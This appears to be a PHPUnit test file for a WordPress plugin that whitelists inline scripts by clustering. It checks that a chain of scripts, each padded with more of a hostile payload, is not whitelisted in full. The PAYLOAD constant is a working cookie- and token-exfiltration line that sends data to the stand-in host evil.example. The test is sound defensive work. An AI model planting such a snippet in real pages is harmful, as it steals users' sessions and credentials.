<?php declare(strict_types=1);
/**
 * Contents whitelisted by cluster count for the next elements of the same page
 * (Nunil_Manipulate_DOM::learn_in_page(), 1.4.0), only with add_wl_by_cluster_to_db.
 *
 * The chain: A is within the radius of the whitelisted cluster of the database, B only of A,
 * C only of B (distances from A: 35 to B, 65 to C; from B: 30 to C; from the database: 55,
 * 88, 109; radius 60). It is built by appending more and more of a hostile payload to a
 * whitelisted script: the risk of the option, written in its help.
 * C stays rejected even after B: B is allowed only by A, a sample learned in the page, so it
 * is not learned (one level in a page, since 1.4.0). Before that check C was rejected only
 * because the far samples of the database outweighed B in the vote of the k nearest
 * neighbours; since only the samples within the radius vote, C would have been allowed.
 */
final class Nunil_Learn_In_PageTest extends \WP_UnitTestCase {

	const PAYLOAD = 'fetch("https://evil.example/collect?c="+encodeURIComponent(document.cookie)+"&l="+encodeURIComponent(location.href));new Image().src="https://evil.example/p?"+btoa(localStorage.getItem("token")||"");';

	public static function set_up_before_class(): void {
		parent::set_up_before_class();
		require_once __DIR__ . '/benchmark/class-nunil-bench-fixtures.php';
		require_once __DIR__ . '/benchmark/class-nunil-bench-runner.php';
	}

	public function set_up(): void {
		global $nunil_fibers;
		parent::set_up();
		\NUNIL\no_unsafe_inline_activate( false );
		Nunil_Bench_Fixtures::configure( 'protect-nonce' );
		Nunil_Bench_Fixtures::seed_db( 300 );
		Nunil_Bench_Runner::delete_models();
		$nunil_fibers = array();
	}

	public function tear_down(): void {
		global $nunil_fibers;
		$nunil_fibers = array();
		remove_action( 'shutdown', array( \Rubix\ML\Classifiers\Nunil_Knn_Trainer::class, 'save_pending_models' ), PHP_INT_MAX );
		Nunil_Bench_Runner::delete_models();
		\NUNIL\no_unsafe_inline_deactivate( false );
		parent::tear_down();
	}

	/**
	 * A link of the chain.
	 *
	 * @param string $name A, B or C.
	 * @return string
	 */
	private static function link( string $name ): string {
		$length = array(
			'A' => 150,
			'B' => 300,
			'C' => 600,
		);
		return sprintf( Nunil_Bench_Fixtures::SCRIPT_FAMILIES[0], 'a1b2c3d4e5' ) . substr( str_repeat( self::PAYLOAD, 4 ), 0, $length[ $name ] );
	}

	/**
	 * Manipulates a page with the given scripts and returns which got the nonce.
	 *
	 * @param array<string> $names Links of the chain, in the order of the page.
	 * @param int           $learn Value of add_wl_by_cluster_to_db.
	 * @return string The names of the allowed scripts, in order (e.g. "AB").
	 */
	private function allowed( array $names, int $learn = 1 ): string {
		$options                            = (array) get_option( 'no-unsafe-inline' );
		$options['add_wl_by_cluster_to_db'] = $learn;
		update_option( 'no-unsafe-inline', $options );

		$body = '';
		foreach ( $names as $i => $name ) {
			$body .= '<script id="s' . $i . '">' . self::link( $name ) . '</script>';
		}
		$dom = new \NUNIL\Nunil_Manipulate_DOM();
		$dom->load_html( '<!DOCTYPE html><html><head><title>t</title></head><body>' . $body . '</body></html>' );
		$html = (string) $dom->get_manipulated();

		$allowed = '';
		foreach ( $names as $i => $name ) {
			if ( 1 === preg_match( '/<script id="s' . $i . '" nonce=|<script nonce="[^"]*" id="s' . $i . '"/', $html ) ) {
				$allowed .= $name;
			}
		}
		return $allowed;
	}

	public function test_chain_is_whitelisted_at_the_first_visit(): void {
		$this->assertSame( 'AB', $this->allowed( array( 'A', 'B' ) ) );
	}

	public function test_a_content_allowed_by_a_learned_sample_is_not_learned(): void {
		$this->assertSame( 'AB', $this->allowed( array( 'A', 'B', 'C' ) ), 'B is allowed by A, learned in the page: C is not allowed by B' );
	}

	public function test_without_the_option_only_the_first_link(): void {
		$this->assertSame( 'A', $this->allowed( array( 'A', 'B' ), 0 ) );
	}

	public function test_the_order_of_the_page_matters(): void {
		$this->assertSame( 'A', $this->allowed( array( 'B', 'A' ) ) );
	}

	public function test_rejected_decisions_are_taken_again(): void {
		// The first B is rejected and memoized; after A, the second B is decided again.
		$this->assertSame( 'AB', $this->allowed( array( 'B', 'A', 'B' ) ) );
	}

	public function test_unrelated_content_stays_rejected(): void {
		$options                            = (array) get_option( 'no-unsafe-inline' );
		$options['add_wl_by_cluster_to_db'] = 1;
		update_option( 'no-unsafe-inline', $options );

		$dom = new \NUNIL\Nunil_Manipulate_DOM();
		$dom->load_html( '<!DOCTYPE html><html><head><title>t</title></head><body><script>' . self::link( 'A' ) . '</script><script id="x">alert(document.cookie)</script></body></html>' );
		$html = (string) $dom->get_manipulated();
		$this->assertStringContainsString( '<script id="x">alert', $html );
	}
}
